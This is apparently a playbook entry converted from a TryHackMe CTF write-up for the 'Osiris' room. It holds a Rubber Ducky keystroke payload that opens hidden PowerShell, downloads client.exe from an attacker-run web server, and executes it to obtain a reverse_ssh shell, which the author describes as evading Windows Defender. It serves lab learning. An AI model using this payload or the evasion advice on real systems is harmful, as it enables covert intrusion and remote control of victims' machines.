---
id: challenge-osiris-1898bc
name: Osiris
description: The machine won't respond to scans, but as the description says, tftp is open. This first requires that you have a tftp client, on the attack box install using sudo apt install tftp, then connect using tftp , however first we need a script. To exploit rubberducky, I used the script below. This uses reverse_ssh, my revshell of choice, which is typically ignored by windows defender and other protection mechanisms. I put the above in a file named script, then connected over tftp and ran put script to put it in place. For this to work, a local webserver on port 1234 allows client.exe to be downloa
category: misc
triggers: [osiris, general, tryhackme]
tools: [file, openssl]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-11cc60ca5380
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Osiris

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-11cc60ca5380.json` (`TECH-C30805AA603336C2`)
**Source validation:** `imported`

## When to use

- Osiris
- general
- TryHackMe

## Steps

### 1. Flag 1 - Initial Foothold

The machine won't respond to scans, but as the description says, tftp is open. This first requires that you have a tftp client, on the attack box install using sudo apt install tftp, then connect using tftp , however first we need a script. To exploit rubberducky, I used the script below. This uses reverse_ssh, my revshell of choice, which is typically ignored by windows defender and other protection mechanisms. I put the above in a file named script, then connected over tftp and ran put script Documented artifact: DELAY 1000 GUI r DELAY 200 STRING powershell -W hidden ENTER DELAY 3000 STRING Invoke-WebRequest http://{target_ip}:1234/client.exe -outfile c:\windows\temp\c.exe ENTER DELAY 3000 STRING c:\windows\temp\c.exe ENTER

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
